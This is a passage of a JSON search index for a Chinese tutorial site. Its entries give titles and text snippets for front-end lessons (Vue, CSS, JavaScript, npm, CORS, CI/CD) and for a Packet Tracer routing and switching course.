  "k": " 项目实战：从零做一个后台 把前面的东西串起来， 做一个能跑、能讲的项目。 ::: tip 前置知识 先看 [路由深入](123 vue router deep.html)、[请求封装与拦截器](124 vue request.html)、[表单与校验](125 vue form.html)、[状态管理](120 vue state.html)。 ::: 一、项目目标 学生信息管理系统 登录页 └── 主布局（侧栏 + 顶栏 + 内容区） ├── 首页（统计卡片） ├── 学生列表（搜索 + 分页 + 增删改） └── 学生详情 二、初始化 bash npm create vite@latest admin template vue cd admin npm install npm install vue router pinia axios element plus npm run dev 三、目录结构 src/ ├── api/ 接口 │ └── student.js ├── assets/ 静态资源 ├── components/ 通用组件 │ └── PageHeader.vue ├── composables/ 组合函数 │ └── useRequest.js ├── layouts/ 布局 │ └── MainLayout.vue ├── router/ 路由 │ └─"
 },
 {
  "t": "HTML 与 CSS 深入",
  "s": "前端进阶 · 语义化、盒模型、Flex、响应式",
  "u": "pages/41-html-css.html",
  "k": " HTML 与 CSS 深入 上一篇只讲了最小必需。 这一篇讲怎么把页面真正做出来。 一、HTML 的几个关键概念 语义化标签 html <header 页头</header <nav 导航</nav <main <article 一篇文章</article <aside 侧栏</aside </main <footer 页脚</footer 为什么不用一堆 <div ？ 屏幕阅读器能读懂（无障碍） 搜索引擎能理解结构（SEO） 你自己半年后能看懂 常用标签速查 标签 用途 div / span 块级 / 行内容器 h1 ~ h6 标题（ 一页只用一个 h1 ） p 段落 a 链接（ target=\"_blank\" 新窗口） img 图片（ alt 必写） ul / ol / li 列表 input / textarea / select 表单 button 按钮（比 a 更适合点击动作） table 表格（ 只用于数据，不用于布局 ） 二、CSS 选择器优先级 css p / 元素 0,0,1 / .card / 类 0,1,0 / top / id 1,0,0 / div.card p / 组合 0,1,2 / 权重规则 ： !important 行内样式 id 类/属性/伪类 元素。 ::: warn 不要用 !important 解决问题 它会让后面的样式再也覆盖不掉，越写"
 },
 {
  "t": "JavaScript 基础",
  "s": "前端进阶 · 变量、数组、DOM、事件、异步",
  "u": "pages/42-js.html",
  "k": " JavaScript 基础 浏览器里只有 JS。 想做出交互，绕不开它。 一、变量与类型 js let count = 0; // 会变的 const name = '张三'; // 不会变的（优先用它） // 类型 typeof 1 // 'number' typeof 'abc' // 'string' typeof true // 'boolean' typeof undefined // 'undefined' typeof null // 'object'（历史遗留的坑） typeof [] // 'object' typeof {} // 'object' ::: tip 用 const，除非真要改 const 不是\"常量值不能变\"，而是\" 不能再指向别的值 \"。 js const arr = [1, 2]; arr.push(3); // ✅ 可以 arr = [9]; // ❌ 不行 ::: 二、函数 js // 普通函数 function add(a, b) { return a + b; } // 箭头函数（更常用） const add2 = (a, b) = a + b; // 默认参数 function greet(name = '陌生人') { return '你好，' + name; } 三、数组：八个必会方法 js const list = [1, "
 },
 {
  "t": "浏览器开发者工具",
  "s": "前端进阶 · F12 的五个面板怎么用",
  "u": "pages/43-devtools.html",
  "k": " 浏览器开发者工具 F12 打开的东西， 90% 的人只用过 10%。 一、五个常用面板 面板 干什么 Elements 看 HTML 结构、改 CSS Console 看报错、执行 JS Sources 调试代码、打断点 Network 看请求、看加载时间 Application 看 Cookie / LocalStorage / 缓存 二、Elements：改样式 1. 点左上角的 箭头图标 （或 Ctrl+Shift+C ） 2. 点页面上的元素 3. 右侧看到 HTML 和 CSS 4. 直接双击改数值 ，实时生效 ::: tip 被划掉的样式 说明被更高优先级覆盖了。 看右下角 Computed 能知道最终生效的是哪条。 ::: 常用操作 ： 操作 快捷键 检查元素 Ctrl + Shift + C 编辑 HTML 双击标签 加样式 右侧 Styles 面板点 + 强制状态 右键元素 → :hover / :focus 三、Console：最直接的求助 js document.querySelectorAll('.card').length $0 // 当前选中的元素 $$('.card') // 类似 jQuery 的快捷选择 copy(obj) // 复制对象到剪贴板 ::: tip 报错先看 Console 红色那行就是错误。点右边文件链接能跳到出错代码行。 看第一"
 },
 {
  "t": "Node.js 与 npm",
  "s": "前端进阶 · package.json、依赖、常见报错",
  "u": "pages/44-nodejs.html",
  "k": " Node.js 与 npm 前端项目离不开它。 理解这两个词，很多报错就懂了。 一、Node.js 是什么 让 JavaScript 跑在浏览器外面。 浏览器里的 JS 只能操作页面；Node 里的 JS 能读写文件、开服务器、跑脚本。 环境 JS 能干什么 浏览器 操作 DOM、发请求 Node.js 读文件、起服务、跑构建 二、npm 是什么 Node 的包管理器 ——装别人写好的代码（叫\"包\"或\"依赖\"）。 npm install vue → 把 vue 下载到 node_modules/ 三、三个核心文件 package.json 项目的\"身份证\"： json { \"name\": \"my app\", \"version\": \"1.0.0\", \"scripts\": { \"dev\": \"vite\", \"build\": \"vite build\" }, \"dependencies\": { \"vue\": \"^3.4.0\" }, \"devDependencies\": { \"vite\": \"^5.0.0\" } } 字段 作用 scripts 自定义命令（ npm run dev ） dependencies 运行时需要的包 devDependencies 只有开发时需要的包 package lock.json 锁定每个包的确切版本 。保证你和小伙伴装出来一模一样。 要提交到 Git （p"
 },
 {
  "t": "CSS 动画与过渡",
  "s": "前端进阶 · transition、transform、关键帧",
  "u": "pages/70-css-anim.html",
  "k": " CSS 动画与过渡 不写 JS， 也能做出很顺的效果。 一、浏览器怎么画出动画 样式变化 → 重新计算样式 → 布局(layout) → 绘制(paint) → 合成(composite) 每一层都有开销。能跳过层的属性，就快。 属性 触发什么 开销 width / height 布局 + 绘制 + 合成 高 background / color 绘制 + 合成 中 transform / opacity 只合成 低 ::: tip 记住这一条 动画只用 transform 和 opacity 。 用这两个属性，浏览器会把它提到独立的合成层，GPU 直接处理。 ::: 二、transition：状态变化时的过渡 css .btn { background: dd7a4e; transform: translateY(0); transition: transform .25s ease, background .25s ease; } .btn:hover { background: c95f4a; transform: translateY( 2px); } 四个要素 ： 部分 含义 transform 对哪些属性做过渡 .25s 时长（150~300ms 最自然） ease 速度曲线 延迟（可省） 第 4 个值 常见缓动 值 感觉 linear 匀速（适合旋转、进度条） ea"
 },
 {
  "t": "前端工程化",
  "s": "前端进阶 · 打包、dist、环境变量",
  "u": "pages/71-build.html",
  "k": " 前端工程化 你写的代码，浏览器不能直接全跑。 中间那道工序叫\"构建\"。 一、为什么要构建 你写的 浏览器 .vue 单文件 不认 SCSS / Less 不认 import 模块 需要打包 最新 JS 语法 老浏览器不认 构建 = 翻译 + 打包 + 压缩。 二、两条命令 bash npm run dev 开发：即时编译，改完自动刷新 npm run build 生产：打包压缩，输出 dist/ 命令 产物 用途 dev 无（在内存里） 本地开发 build dist/ 目录 部署上线 ::: danger 别把源码传上服务器 要传的是 dist/ ，不是整个项目。 node_modules 几百 MB，传上去也没用。 ::: 三、dist 里有什么 dist/ ├── index.html └── assets/ ├── index a1b2c3.js 带哈希 ├── index d4e5f6.css └── logo 789abc.png 文件名带哈希 ：内容一变名字就变，浏览器不会用旧缓存。 这就是为什么可以给静态资源设\"缓存一年\"。 四、环境变量 .env 所有环境 .env.development 开发 .env.production 生产 ini VITE_API_URL=https://api.example.com js const url = import.me"
 },
 {
  "t": "接口联调与跨域",
  "s": "前端进阶 · CORS、代理、反代",
  "u": "pages/72-cors.html",
  "k": " 接口联调与跨域 「后端说接口好了，我一请求就报错」—— 多半是跨域。 ::: tip 前置知识 先看 [一次网页访问的完整过程](31 http.html)。 ::: 一、同源策略是什么 浏览器规定： 只有同源（协议+域名+端口都一样）的页面才能互相请求。 http://localhost:5173 → http://localhost:3000 跨端口 = 跨域 http://a.com → https://a.com 跨协议 = 跨域 为什么要有这个？ 防止你打开的坏网站偷你另一个网站的登录态。 二、跨域报错长什么样 Access to XMLHttpRequest at 'http://localhost:3000/api' from origin 'http://localhost:5173' has been blocked by CORS policy 关键词：CORS、blocked。 ::: warn 注意 报错是 浏览器拦的 ，不是服务器拒绝。 用 Postman / curl 请求是通的，所以后端会说\"我这边没问题\"。 ::: 三、三种解决方式 ① 后端加响应头（推荐） Access Control Allow Origin: http://localhost:5173 Access Control Allow Methods: GET,POST,PUT,DE"
 },
 {
  "t": "UI 组件库",
  "s": "前端进阶 · Element Plus 怎么用",
  "u": "pages/73-ui-lib.html",
  "k": " UI 组件库：为什么几乎没人从零写按钮 你以为是在\"省时间\"， 其实是在省一整年的调试。 一、从零写一个按钮有多难 看起来很简单： html <button class=\"btn\" 按钮</button 但一个能用的按钮要考虑： 问题 你要处理 主按钮/次按钮/危险按钮 三套样式 悬停/按下/禁用 三种状态 加载中 转圈 + 禁止点击 图标按钮 图标与文字间距 不同尺寸 小/中/大 键盘可访问 focus 样式、Enter 触发 屏幕阅读器 aria 属性 一个组件库里的按钮，背后是几十行 CSS + 无障碍处理。 二、组件库给你的真正价值 价值 说明 一致性 全站按钮长得一样 无障碍 键盘、读屏器能用 边界情况 长文本、空数据、加载失败都有处理 可维护 有文档、有社区、有更新 你省的不是\"写样式\"的时间，是\"想到这些情况\"的时间。 三、Vue 生态怎么选 库 风格 适合 Element Plus 企业后台 管理系统（最常用） Ant Design Vue 企业中台 数据密集页面 Naive UI 轻量、TypeScript 友好 新项目、喜欢简洁 Vant 移动端 微信 H5、手机页面 Tailwind CSS 原子化 CSS，不是组件库 想完全自定义 ::: tip 选型建议 做后台选 Element Plus，做手机页选 Vant，想自己设计就 Tailwind。 别纠结太"
 },
 {
  "t": "前端性能优化",
  "s": "前端进阶 · Lighthouse、懒加载、缓存",
  "u": "pages/74-performance.html",
  "k": " 前端性能优化 用户等 3 秒就关页面。 快，就是体验。 ::: tip 前置知识 先看 [浏览器开发者工具](43 devtools.html) 的 Network 面板。 ::: 一、先测量，再优化 F12 → Lighthouse（或 Performance 面板）→ 生成报告 关注四个指标： 指标 含义 目标 FCP 首次渲染 < 1.8s LCP 最大内容渲染 < 2.5s CLS 布局偏移 < 0.1 TTI 可交互时间 < 3.8s ::: warn 别看感觉 \"我觉得挺快的\"不算数。 用数据说话。 ::: 二、加载优化（最见效） ① 图片 做法 效果 压缩（TinyPNG） 体积减半 用 WebP 比 JPG 小 30% 懒加载 首屏只加载可见的 设置宽高 防布局抖动（CLS） html <img src=\"a.webp\" width=\"600\" height=\"400\" loading=\"lazy\" alt=\"\" ② 代码分割 js // 路由懒加载 const Detail = () = import('./views/Detail.vue') 首屏只加载首页的代码。 ③ 压缩与 CDN 构建工具会自动压缩 JS/CSS 静态资源走 CDN 三、渲染优化 问题 解决 长列表卡 虚拟滚动 频繁重排 用 transform 代替 top 计算太重 用 compute"
 },
 {
  "t": "CSS 选择器与优先级",
  "s": "前端进阶 · 权重怎么算、为什么样式不生效",
  "u": "pages/108-css-selectors.html",
  "k": " CSS 选择器与优先级 样式不生效， 90% 是优先级的问题。 ::: tip 前置知识 先看 [HTML 与 CSS 深入](41 html css.html)。 ::: 一、五类基础选择器 css { } 通配，所有元素（慎用，性能差） p { } 元素选择器 .card { } 类选择器（最常用） top { } id 选择器（一个页面只能有一个） a:hover { } 伪类 二、组合选择器 写法 含义 例子 A B 后代（任意层级） .card p A B 直接子元素 .list li A + B 紧邻的下一个兄弟 h2 + p A ~ B 后面所有兄弟 h2 ~ p A, B 并列 h1, h2 和空格差很多 ：前者只选直接子级。 三、属性选择器 css input[type=\"text\"] { } a[href^=\"https\"] { } 以 https 开头 a[href$=\".pdf\"] { } 以 .pdf 结尾 a[href =\"github\"] { } 包含 github 按特征选中元素 ，比加类名灵活。 四、伪类：按状态选 伪类 什么时候 :hover 鼠标悬停 :focus 获得焦点 :active 正在点击 :first child 是第一个子元素 :last child 是最后一个 :nth child(2n) 第偶数个 :not(.active)"
 },
 {
  "t": "盒模型与尺寸",
  "s": "前端进阶 · margin 合并、单位、居中、overflow",
  "u": "pages/109-css-box.html",
  "k": " 盒模型与尺寸 「为什么设置了宽度 100px，实际占 120px？」—— 盒模型。 ::: tip 前置知识 先看 [CSS 选择器与优先级](108 css selectors.html)。 ::: 一、四层结构 ┌───────── margin（外边距，推开别人）─────────┐ │ ┌──── border（边框）──────────────────┐ │ │ │ ┌─ padding（内边距，撑开自己）──┐ │ │ │ │ │ content（内容） │ │ │ │ │ └───────────────────────────────┘ │ │ │ └─────────────────────────────────────┘ │ └─────────────────────────────────────────────┘ 二、默认盒模型的问题 css .box { width: 100px; padding: 10px; border: 1px solid 000; } 实际占据宽度 = 100 + 10×2 + 1×2 = 122px。 因为默认 box sizing: content box ——宽度只算 content。 三、解决：border box css { box sizing: border box; } 之后 width 包含 padding"
 },
 {
  "t": "Flex 与 Grid",
  "s": "前端进阶 · 一维/二维布局、position、z-index",
  "u": "pages/110-css-layout.html",
  "k": " 布局：Flex 与 Grid 现代 CSS 布局， 这两个就够用了。 ::: tip 前置知识 先看 [盒模型与尺寸](109 css box.html)。 ::: 一、Flex：一维排列 css .row { display: flex; gap: 16px; justify content: space between; / 主轴 / align items: center; / 交叉轴 / } 主轴方向 css flex direction: row; / 默认：横着排 / flex direction: column; / 竖着排 / 改方向后，justify 和 align 的作用轴会互换。 对齐方式 值 效果 flex start 起点对齐 center 居中 flex end 终点对齐 space between 两端对齐，中间均分 space around 每项两侧有间距 space evenly 所有间距相等 子元素控制 css .item { flex: 1; } 平分剩余空间 .item { flex: 0 0 200px; } 不伸不缩，固定 200px .item { flex grow: 2; } 占两份 .item { order: 1; } 排到最前 .item { align self: flex end; } 单独对齐 ::: tip flex"
 },
 {
  "t": "响应式设计",
  "s": "前端进阶 · 媒体查询、流式布局、移动优先",
  "u": "pages/111-css-responsive.html",
  "k": " 响应式设计 一个页面， 手机上也能看。 ::: tip 前置知识 先看 [Flex 与 Grid](110 css layout.html)。 ::: 一、第一步：viewport html <meta name=\"viewport\" content=\"width=device width, initial scale=1.0\" 不加这行，手机浏览器会假装自己是 980px 宽的桌面屏 ，然后整体缩小，字小到看不清。 二、媒体查询 css / 默认：手机样式 / .card { width: 100%; } / ≥ 768px（平板） / @media (min width: 768px) { .card { width: 48%; } } / ≥ 1200px（桌面） / @media (min width: 1200px) { .card { width: 32%; } } ::: tip 移动优先 先写小屏，再用 min width 往上加。 反过来（max width 从大往小写）也行，但覆盖关系容易乱。 ::: 常用断点 宽度 设备 < 576 手机 576~768 大手机 768~992 平板 992~1200 小桌面 1200 桌面 不用死记，按你的设计稿定。 三、流式布局（不用媒体查询） css .container { width: min(1200px, 92"
 },
 {
  "t": "TypeScript 入门",
  "s": "前端进阶 · 类型、接口、泛型、在 Vue 里用",
  "u": "pages/163-typescript.html",
  "k": " TypeScript 入门 JavaScript 加类型， 大项目少踩一半坑。 一、先看一个真实场景 js function add(a, b) { return a + b } add(1, 2) // 3 ✅ add(\"1\", 2) // \"12\" 不报错，但结果不对 add({}, []) // 运行时才炸 JS 的错误要到运行时才暴露。 ts function add(a: number, b: number): number { return a + b } add(\"1\", 2) // 编辑器直接标红，根本不用运行 这就是 TS 的全部价值：把错误提前到写代码的时候。 二、基本类型 ts let name: string = \"张三\" let age: number = 18 let ok: boolean = true let list: number[] = [1, 2, 3] let list2: Array<number = [1, 2, 3] 类型 用在哪 any 关闭检查 （尽量别用） unknown 安全版 any（用之前要判断） void 函数没有返回值 never 永远不会返回（抛错/死循环） 三、接口与类型别名 ts interface User { id: number name: string age?: number // 可选 readon"
 },
 {
  "t": "多环境配置",
  "s": "前端进阶 · .env、构建注入、密钥管理",
  "u": "pages/164-multi-env.html",
  "k": " 多环境配置 开发、测试、生产， 配置不能写死。 ::: tip 前置知识 先看 [前端工程化](71 build.html)、[部署实战](79 deploy.html)。 ::: 一、为什么需要多环境 环境 用途 接口地址 development 本地开发 http://localhost:3000 test 测试服 http://test.api.com production 线上 https://api.com 写死在代码里，每次发版都要改。 二、.env 文件 .env 所有环境共用 .env.development 开发 .env.production 生产 ini .env.production VITE_API_URL=https://api.example.com VITE_APP_TITLE=学生管理系统 js const url = import.meta.env.VITE_API_URL const isDev = import.meta.env.DEV ::: tip Vite 只暴露 VITE_ 开头 其他变量（比如数据库密码） 不会进前端代码 。 这是防止误泄露。 ::: 三、不同工具的前缀 工具 前缀 Vite VITE_ Vue CLI VUE_APP_ Create React App REACT_APP_ Next.js NEXT_PUBLIC"
 },
 {
  "t": "Git Hooks 与 CI/CD",
  "s": "前端进阶 · husky、GitHub Actions、自动部署",
  "u": "pages/165-cicd.html",
  "k": " Git Hooks 与 CI/CD 让机器去检查， 别靠人自觉。 一、先说两个概念 缩写 全称 干什么 CI 持续集成 每次提交自动构建 + 测试 CD 持续交付/部署 自动发布 一句话：推代码 → 机器自动跑一遍检查 → 通过了自动上线。 二、Git Hooks：提交前就把关 在 git 操作前后自动执行的脚本 ，放在 .git/hooks/ 。 最常用的两个： Hook 时机 pre commit 提交前（格式、lint） commit msg 检查提交信息格式 ::: tip 为什么要这个 问题在本地暴露，比在 CI 上暴露快十倍。 不用等推送、不用等流水线。 ::: 三、用 husky + lint staged bash npm install D husky lint staged npx husky init package.json ： json \"lint staged\": { \" .{js,ts,vue}\": [\"eslint fix\", \"prettier write\"], \" .{css,scss,md}\": [\"prettier write\"] } .husky/pre commit ： bash npx lint staged 现在提交前会自动格式化 + 检查。 ::: warn 别养成 no verify 的习惯 git commit no veri"
 },
 {
  "t": "前端排错实战",
  "s": "前端进阶 · 白屏、样式、接口、打包后",
  "u": "pages/166-frontend-debug.html",
  "k": " 前端排错实战 前端报错看着吓人， 其实套路就那几个。 ::: tip 前置知识 先看 [浏览器开发者工具](43 devtools.html)、[调试与排错思维](80 debug.html)。 ::: 一、五类常见问题 ① 页面白屏 ② 样式不对 ③ 点击没反应 ④ 接口报错 ⑤ 打包后不正常 二、白屏怎么查 1. F12 → Console，看有没有红字 2. Network，看 JS 有没有 404 3. 看 Elements，body 里有没有内容 现象 原因 Console 有 Unexpected token 语法错误 / 浏览器不支持 资源 404 路径错（尤其打包后） 只显示 HTML 骨架 JS 报错，没挂载 Cannot read property of undefined 数据没拿到就渲染了 ::: tip 白屏第一步永远是看 Console 不打开控制台就问\"为什么白了\"，等于闭着眼睛修车。 ::: 三、样式不对 1. F12 选中元素 2. 看 Styles 面板 3. 划掉的 = 被覆盖 4. 灰色的 = 语法错误/无效 常见原因： 原因 排查 优先级不够 提高选择器权重 作用域问题 scoped 导致选择不到 被全局样式覆盖 看最终生效值 类名拼错 对比代码与 DOM ::: warn Vue 的 scoped <style scoped 只作用于当"
 },
 {
  "t": "移动端适配",
  "s": "前端进阶 · viewport、安全区、1px、常见坑",
  "u": "pages/193-mobile.html",
  "k": " 移动端适配 你做的页面， 一半以上的人是用手机看的。 一、先看最常见的三个翻车 ① 手机上字小得像蚂蚁 ② 出现横向滚动条 ③ 按钮点不中 原因分别是：没写 viewport、有元素超宽、点按区域太小。 二、第一步：viewport html <meta name=\"viewport\" content=\"width=device width, initial scale=1.0\" ::: danger 不加会怎样 手机浏览器会 假装自己是 980px 宽的桌面屏 ，然后把整页缩小。 结果：字小、点不准。 这一行是移动适配的地基。 ::: 三、第二步：单位怎么选 单位 相对 场景 px 绝对 边框、1px 细线 % 父元素 宽度 rem 根字号 整体缩放 vw 视口宽 流式布局 dvh 动态视口高 全屏布局 ::: warn 100vh 在手机上是错的 地址栏收起/展开会改变视口高度， 100vh 会超出屏幕。 用 100dvh 。 ::: 四、第三步：布局 优先用\"自动换行\"而不是媒体查询： css .cards { display: grid; grid template columns: repeat(auto fit, minmax(160px, 1fr)); gap: 12px; } 这一句就能自适应，不用写断点。 需要断点时： css @media (min width"
 },
 {
  "t": "小程序入门",
  "s": "前端进阶 · WXML、setData、跨端方案",
  "u": "pages/194-miniprogram.html",
  "k": " 小程序入门 不用下载就能用， 国内很常见的一种应用形态。 ::: tip 前置知识 先看 [网页三件套](11 web basic.html)、[Vue 是什么](12 vue.html)。 ::: 一、小程序是什么 运行在微信/支付宝里的\"轻应用\"。 特点 说明 免安装 扫一下就能用 有平台能力 支付、分享、定位 体积小 主包 ≤ 2MB 审核 上线要过平台审核 二、技术栈 WXML ≈ HTML（标签不一样） WXSS ≈ CSS JS ≈ JavaScript JSON ≈ 配置 会前端，学小程序很快。 三、项目结构 pages/ index/ index.wxml index.wxss index.js index.json app.js app.json app.wxss 四、一个页面 html <! index.wxml <view class=\"card\" <text {{ title }}</text <button bindtap=\"onTap\" 点我</button </view js // index.js Page({ data: { title: '你好' }, onTap() { this.setData({ title: '被点了' }) } }) 概念 说明 data 页面数据 setData 唯一 能更新视图的方法 bindtap 点击事件 ::"
 },
 {
  "t": "路由交换学习路线",
  "s": "路由交换课程 · 十课，全程动手实验",
  "u": "pages/route00-track.html",
  "k": " 路由交换学习路线：从\"两台电脑通信\"到能做完实验 这门课对应你的 路由交换技术 考试， 每一课都在 Packet Tracer 里动手。 ![十课，全程动手实验](../assets/img/c route.svg) 一、这门课假设你什么都不会 如果你： 不知道网线怎么接 没听过 IP、子网、VLAN 打开 Packet Tracer 不知道从哪下手 这门课从\"两台电脑怎么说话\"开始。 二、学完能做什么 阶段 能力 第 1~3 课 能配通两台/多台电脑，会算子网 第 4~6 课 能做 VLAN 隔离、能配路由 第 7~9 课 会动态路由、ACL、NAT、DHCP 第 10 课 能独立做完一个综合实验 考试题基本都是这些的组合。 三、课程顺序 课 标题 学完你会 01 [网络是什么：两台电脑怎么通信](route01 basic.html) 在 PT 里 ping 通两台电脑 02 交换机与 IP 配置 多台电脑组一个局域网 03 子网划分 会算网络地址和可用范围 04 VLAN 与 Trunk 把一个交换机切成两个网 05 路由基础 跨网段通信 06 静态路由与默认路由 让全网通 07 动态路由 RIP 与 OSPF 配协议让路由自己学 08 ACL 控制谁能访问谁 09 NAT 与 DHCP 让内网上外网、自动分配 IP 10 综合实验 把前面全用上 四、你需要准备 准备 说明"
 },
 {
  "t": "第 1 课：网络是什么",
  "s": "路由交换课程 · 两台电脑 ping 通、IP 与掩码",
  "u": "pages/route01-basic.html",
  "k": " 第 1 课：网络是什么 这一课结束时， 你会让两台电脑互相 ping 通。 这一课在整条路的哪里 第1课 网络是什么 ← 你在这里 第2课 交换机与 IP 第3课 子网划分 一、先回答一个问题 两台电脑怎么\"说话\"？ 想象两个人： 要有 ① 一根线连着（物理） ② 互相知道对方是谁（地址） ③ 说同一种话（协议） 网络就是这三件事。 二、装 Packet Tracer 1. 去思科官网注册（免费的 Cisco Networking Academy 账号） 2. 下载 Cisco Packet Tracer 3. 安装，打开 第一次打开会让你登录，用刚注册的账号。 ::: warn 找不到下载 搜索 \"Cisco Packet Tracer download\"，进 netacad.com 官网。 别从第三方站下，容易带毒。 ::: 三、认识界面 左上工具栏： 🖱 选择工具（点设备） 🔌 连线工具（闪电图标） ✉ 信封（发简单数据包） 📄 加备注 中间：工作区（放设备的地方） 下方设备栏： 路由器 / 交换机 / 终端设备 / 连接线 常用的就三个 ：选择、连线、终端设备。 四、认识两种设备 PC（终端设备） Desktop 标签里能： IP Configuration ← 配 IP Command Prompt ← 敲 ping 交换机（Switch） 用来连接多台设备，本身不需要"
 },
 {
  "t": "第 2 课：交换机与 IP 配置",
  "s": "路由交换课程 · MAC 表、ARP、广播域",
  "u": "pages/route02-switch.html",
  "k": " 第 2 课：交换机与 IP 配置 两台电脑直连能通， 四台呢？ 这一课在整条路的哪里 第1课 网络是什么 第2课 交换机与IP ← 你在这里 第3课 子网划分 一、问题：四台电脑怎么连 宿舍四台电脑要互传文件。 方案 A：两两直连 1—2, 1—3, 1—4, 2—3, 2—4, 3—4 需要 6 根线 十台电脑要 45 根线。 不可能。 方案 B：中间放一个盒子，大家都连它 ┌──── PC1 │ PC4 ── 交换机 ── PC2 │ └──── PC3 这就是交换机。 二、交换机在做什么 按 MAC 地址转发。 每台设备的网卡有一个 MAC 地址 （出厂固定，形如 00:1A:2B:3C:4D:5E ）。 交换机内部维护一张表： MAC 地址 端口 00:1A:...:01 Fa0/1 ← PC1 在这 00:1A:...:02 Fa0/2 ← PC2 在这 收到一个包，看目的 MAC，查表，从对应端口发出去。 ::: tip 二层设备 交换机工作在 数据链路层 ，只看 MAC，不看 IP。 所以它几乎不需要配置 ——插上就能用。 ::: 三、实验一：四台电脑组局域网 ① 拓扑 PC1 ─┐ PC2 ─┼─ Switch1 PC3 ─┤ PC4 ─┘ 从底部拖 2960 交换机 一台、 PC 四台，用 直通线 连。 ② 配 IP 设备 IP 掩码 PC1 192.168.1"
 },
 {
  "t": "第 3 课：子网划分",
  "s": "路由交换课程 · 块大小法、借位、判同网段",
  "u": "pages/route03-subnet.html",
  "k": " 第 3 课：子网划分 考试必考， 而且真的会用。 这一课在整条路的哪里 第2课 交换机与IP 第3课 子网划分 ← 你在这里 第4课 VLAN 一、为什么需要划分 192.168.1.0/24 这个网段，最多 254 台 设备。 真实需求： 部门 需要台数 财务 20 市场 60 技术 100 服务器 10 如果全塞一个网段： 广播包人人收到（性能差） 财务的电脑能直接访问服务器（不安全） 出问题难排查 所以要拆成多个\"小网段\"。 二、掩码到底在说什么 IP： 192.168.1.1 掩码：255.255.255.0 掩码里 1 的部分是\"网络位\"，0 的部分是\"主机位\"。 255.255.255.0 = 11111111.11111111.11111111.00000000 ↑ 24 个 1，8 个 0 24 位网络位 → 记作 /24 8 位主机位 → 能容纳 2⁸ = 256 个地址 ::: tip 一句话 掩码告诉你：前几位一样，才算同一个网段。 ::: 三、三个必算的值 以 192.168.1.10/24 为例： 值 怎么算 结果 网络地址 主机位全变 0 192.168.1.0 广播地址 主机位全变 1 192.168.1.255 可用范围 网络+1 ~ 广播−1 192.168.1.1 ~ .254 可用数量 2^主机位 − 2 254 为什么减 2？ 网络地址和广"
 },
 {
  "t": "第 4 课：VLAN 与 Trunk",
  "s": "路由交换课程 · 逻辑隔离、跨交换机、排查",
  "u": "pages/route04-vlan.html",
  "k": " 第 4 课：VLAN 与 Trunk 同一个交换机上的电脑， 怎么让它们\"互相看不见\"？ 这一课在整条路的哪里 第2课 交换机与IP 第3课 子网划分 第4课 VLAN ← 你在这里 第5课 路由基础 一、问题 公司的财务和市场， 各买了一台交换机不划算 。 一台交换机，接 20 台电脑 ├── 财务 10 台（192.168.10.x） └── 市场 10 台（192.168.20.x） 问题 ：只要它们在同一台交换机上， 改个 IP 就能互相访问 。 交换机不隔离广播域 （上一课讲过）。 二、VLAN 是什么 在同一个物理交换机上，划分出多个\"逻辑交换机\"。 Switch1 ┌────────────┐ │ VLAN 10 │ ← 财务（Fa0/1~10） │ VLAN 20 │ ← 市场（Fa0/11~20） └────────────┘ VLAN 10 和 VLAN 20 之间默认完全隔离 ，就像两台独立的交换机。 好处 说明 隔离广播 广播只在本 VLAN 内 安全 不同 VLAN 不能直接通信 灵活 按部门分，不用换线 省钱 一台交换机当多台用 三、实验一：单交换机划分 VLAN ① 拓扑 PC1 ─ Fa0/1 ┐ PC2 ─ Fa0/2 ┘ VLAN 10（财务） PC3 ─ Fa0/3 ┐ PC4 ─ Fa0/4 ┘ VLAN 20（市场） ② 配 IP 设备 "
 },
 {
  "t": "第 5 课：路由基础",
  "s": "路由交换课程 · 网关、路由器、直连路由",
  "u": "pages/route05-route.html",
  "k": " 第 5 课：路由基础 VLAN 之间不通、网段之间不通—— 都缺一个\"会找路\"的设备。 这一课在整条路的哪里 第3课 子网划分 第4课 VLAN 第5课 路由基础 ← 你在这里 第6课 静态路由 一、先把问题摆清楚 第 2 课你验证过： 192.168.1.1 ping 不通 192.168.2.4 。 为什么？ PC1: 192.168.1.1/24 PC4: 192.168.2.4/24 PC1 一算： 对方的前 24 位和我不同 → 不是我这个网段的。 于是它不会直接发出去，而是 交给\"网关\" 。 可是网关是空的 → 发不出去 → 不通。 二、网关：电脑的\"出口\" 网关就是\"我不认识的目的地，都交给它\"。 PC1 的网关：192.168.1.254 ↓ 不认识 192.168.2.4 → 交给 192.168.1.254 网关通常就是路由器的接口地址。 三、路由器是什么 一台设备有多个接口，每个接口连一个网段。 ┌─ Gi0/0: 192.168.1.254 （连 192.168.1.0/24） 路由器 ┤ └─ Gi0/1: 192.168.2.254 （连 192.168.2.0/24） 它做的事： 收到包 → 看目的 IP → 查路由表 → 从对应接口发出去 ::: tip 交换机 vs 路由器 交换机 路由器 看什么 MAC 地址 IP 地址 作用范围 同一网段内 "
 },
 {
  "t": "第 6 课：静态路由",
  "s": "路由交换课程 · 下一跳、默认路由、管理距离",
  "u": "pages/route06-static.html",
  "k": " 第 6 课：静态路由与默认路由 直连路由只覆盖\"我直接连着的网段\"—— 更远的怎么办？ 这一课在整条路的哪里 第4课 VLAN 第5课 路由基础 第6课 静态路由 ← 你在这里 第7课 动态路由 一、先看问题 三台路由器串起来： PC1 ─ R1 ── R2 ── R3 ─ PC3 1.0/24 2.0/24 3.0/24 R1 的路由表里只有 192.168.1.0/24 和跟 R2 相连的网段。 它 不知道 192.168.3.0/24 在哪。 → PC1 ping PC3 不通 。 二、静态路由：手动告诉它 bash ip route 目标网段 掩码 下一跳 bash ! R1：去 3.0/24，交给 R2（192.168.2.2） ip route 192.168.3.0 255.255.255.0 192.168.2.2 读作 ：要去 192.168.3.0/24 ，把包交给 192.168.2.2 。 ::: tip 下一跳写谁 写\"离你最近的、能往那个方向走的那个接口地址\"。 R1 往右走，最近的邻居是 R2 的 192.168.2.2 。 ::: 三、实验：三台路由器打通 ① 拓扑与地址规划 PC1 ── R1 ── R2 ── R3 ── PC3 1.0/24 2.0/24 3.0/24 设备 接口 IP PC1 — 192.168.1.1/24，网关 192."
 },
 {
  "t": "第 7 课：动态路由 RIP 与 OSPF",
  "s": "路由交换课程 · 跳数 vs 开销、邻居、区域",
  "u": "pages/route07-ospf.html",
